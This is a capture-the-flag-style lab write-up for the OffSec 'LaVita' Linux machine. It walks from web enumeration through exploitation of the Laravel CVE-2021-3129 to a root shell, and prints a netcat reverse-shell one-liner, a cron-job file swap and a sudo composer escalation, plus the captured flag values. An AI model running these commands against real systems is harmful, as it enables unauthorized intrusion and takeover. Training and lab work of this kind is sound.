# Lab Report - LaVita


# Overview 
---
- **Difficulty**: Intermediate
- **Community Rating**: Hard
- **Platform**: Linux
- **Link**: https://portal.offsec.com/machine/lavita-150736/overview/details

## Resolution Summary 
---
An exposed `Register` portal allowed us to gain an authenticated access to the web application on port 80. This access permitted us to enabled the `DEBUG` mode on the Laravel application, leading to the exploitation of CVE-2021-3129, granting us a foothold on the target. Afterwards, we comprised the `skunk` user by abusing a writable binary that they were running in a cron job. Finally, we abused `sudo` privileges on the `composer` binary by combining it with a wildcard abuse. 

# Information Gathering 
---
- First of all, we performed an Nmap scan in order to reveal available services on the target. We discovered a web application running on port 80:
```bash
sudo nmap 192.168.194.38 -p- -vv
```
<p align="center">
  <img src="./assets/Screenshots/1.png" />
</p>


- Since the web application did not seem to offer much features, we decided to enumerate web directories. We noticed two directories that proved to be useful: `/.git/logs/` and `/register`
```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt:FUZZ -u http://192.168.194.38/FUZZ -t 180 -ic
```
<p align="center">
  <img src="./assets/Screenshots/2.png" />
</p>


- After accessing the `/.git/logs/` directory, we found that the application was running `Laravel v8.4.0`:
```bash
http://192.168.194.38/.git/logs
```
<p align="center">
  <img src="./assets/Screenshots/3.png" />
</p>


- The second directory allowed us to register a new user, which we did and gained an authenticated access to the web application: 
```bash
http://192.168.194.38/register
```
<p align="center">
  <img src="./assets/Screenshots/4.png" />
</p>


- After doing so, we noticed that we could enable debug mode, which we did:
```bash
http://192.168.194.38/home
```
<p align="center">
  <img src="./assets/Screenshots/5.png" />
</p>


# Exploitation
---
- Having debug mode enabled on Laravel `8.4.0`, we could exploit `CVE-2021-3129`,  a RCE exploit.
- Using the following [PoC](https://github.com/joshuavanderpoll/CVE-2021-3129), we could confirm that we had RCE on the target: 
```bash
python3 CVE-2021-3129.py --host http://192.168.194.38 --exec id
```
<p align="center">
  <img src="./assets/Screenshots/6.png" />
</p>


- Having that in mind, we set up a listener: 
```bash
penelope -p 80
```

- Then we executed a reverse shell, allowing us to gain a foothold on the target: 
```bash
python3 CVE-2021-3129.py --host http://192.168.194.38 --exec 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 192.168.45.210 80 >/tmp/f'
```
<p align="center">
  <img src="./assets/Screenshots/7.png" />
</p>


# Privilege Escalation
---
- After having a shell session, we transferred the `pspy64` binary to the target in order to inspect running cronjobs. We noticed that the `skunk` user (1001) was executing a PHP script we had full permissions over: 
```bash
./pspy64 -pf -i 1000
```
<p align="center">
  <img src="./assets/Screenshots/8.png" />
</p>


- Knowing that, we set up a listener: 
```bash
penelope -p 22
```

- Then we replace the `/var/www/html/lavita/artisan` binary with a PHP reverse shell, allowing us to gain a new shell session as `skunk`: 
```bash
rm /var/www/html/lavita/artisan
nano /var/www/html/lavita/artisan #Input your PHP reverse shell
chmod +x /var/www/html/lavita/artisan
```
<p align="center">
  <img src="./assets/Screenshots/9.png" />
</p>


- Noticing that `skunk` was a member of the `sudo` group, we listed commands he could use with sudo (without a password, since we did not have his). We found out that we could use `composer` with `sudo`: 
```bash
sudo -l
```
<p align="center">
  <img src="./assets/Screenshots/10.png" />
</p>


- Although the working directory was fixed, we could abuse the wildcard and the sudo privileges to gain a root shell.
- First, using our previous shell as `www-data`, we created a file that we needed for the abuse: 
```bash
cd /var/www/html/lavita/
echo '{"scripts":{"x":"/bin/sh"}}' >composer.json
```
<p align="center">
  <img src="./assets/Screenshots/11.png" />
</p>


- Afterwards, we came back to our shell as `skunk` and gained a root shell: 
```bash
sudo /usr/bin/composer --working-dir\=/var/www/html/lavita  run-script x
yes
id
```
<p align="center">
  <img src="./assets/Screenshots/12.png" />
</p>


- Finally, we collected all the flags: 
```bash
cat /home/skunk/local.txt && cat /root/proof.txt && id && ip a
```
<p align="center">
  <img src="./assets/Screenshots/13.png" />
</p>


# Trophy 
---
**local.txt → `9289f4ff97be6843170e0e8c59a4894a`**  

**proof.txt → `0e822e9b3d1a2961c97957614634a813`**

